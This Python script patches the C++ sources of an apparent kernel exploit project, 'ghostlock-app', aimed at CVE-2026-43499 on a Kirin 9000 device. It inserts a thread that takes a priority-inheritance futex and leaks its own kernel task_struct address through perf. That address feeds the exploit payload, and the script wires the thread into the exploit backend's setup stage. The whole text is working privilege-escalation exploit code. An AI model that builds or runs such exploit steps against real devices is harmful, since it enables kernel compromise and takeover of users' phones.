"""P1 (take 3): a witness thread locks a PI futex early and leaks its own
task_struct, so the payload can use a REAL task as lock->owner."""

p = r'E:\Kirin9000-43499\ghostlock-app\src\core\support\util.cpp'
s = open(p, encoding='utf-8').read()

anchor = '    uintptr_t prepare_kernel_page(const memory::WriteRequest *request) {'
witness = '''    /* P1: the payload needs a real task_struct as lock->owner.  init_task is
     * CPU0's idle task and touching its pi_lock/pi state from a boost chain is
     * hostile, so spawn a witness thread that really owns a PI futex, has it
     * leak its own task via perf (sp_el0 == current), and park there. */
    static uint32_t g_witness_futex;

    static void *owner_witness_thread(void *arg) {
        (void) arg;
        struct timespec to = {.tv_sec = 0, .tv_nsec = 50000000};
        (void) syscall(SYS_futex, &g_witness_futex, FUTEX_LOCK_PI, 0, &to, nullptr, 0);
        const uintptr_t self_task = attack::perf_find_task();
        session::g_exploit_session.race.owner_task.store(self_task);
        pr_info("[p1] witness owner task=0x%016zx\\n", static_cast<size_t>(self_task));
        for (;;) pause();
        return nullptr;
    }

    int32_t start_owner_witness(void) {
        pthread_t th;
        pthread_attr_t attr;
        pthread_attr_init(&attr);
        pthread_attr_setdetachstate(&attr, PTHREAD_CREATE_DETACHED);
        if (pthread_create(&th, &attr, owner_witness_thread, nullptr) != 0) {
            pr_warning("witness thread create failed\\n");
            return -1;
        }
        for (int32_t i = 0; i < 2000; i++) {
            if (session::g_exploit_session.race.owner_task.load() != 0) return 0;
            usleep(1000);
        }
        pr_warning("witness owner task not leaked\\n");
        return -1;
    }

'''
assert anchor in s
s = s.replace(anchor, witness + anchor, 1)
if '#include <pthread.h>' not in s:
    s = s.replace('#include "common.h"', '#include "common.h"\n#include <pthread.h>', 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)

# declare it
p2 = r'E:\Kirin9000-43499\ghostlock-app\src\core\support\util.hpp'
h = open(p2, encoding='utf-8').read()
if 'start_owner_witness' not in h:
    h = h.replace('uintptr_t prepare_kernel_page(', 'int32_t start_owner_witness(void);\nuintptr_t prepare_kernel_page(', 1)
    open(p2, 'w', encoding='utf-8', newline='\n').write(h)

# call it before the W stages
p3 = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
b = open(p3, encoding='utf-8').read()
old = '        session.heap.init();\n        support::disable_rseq_for_thread();'
new = ('        session.heap.init();\n        support::disable_rseq_for_thread();\n'
       '        (void) support::start_owner_witness();')
assert old in b
b = b.replace(old, new, 1)
open(p3, 'w', encoding='utf-8', newline='\n').write(b)
print('witness owner thread wired into run_setup')
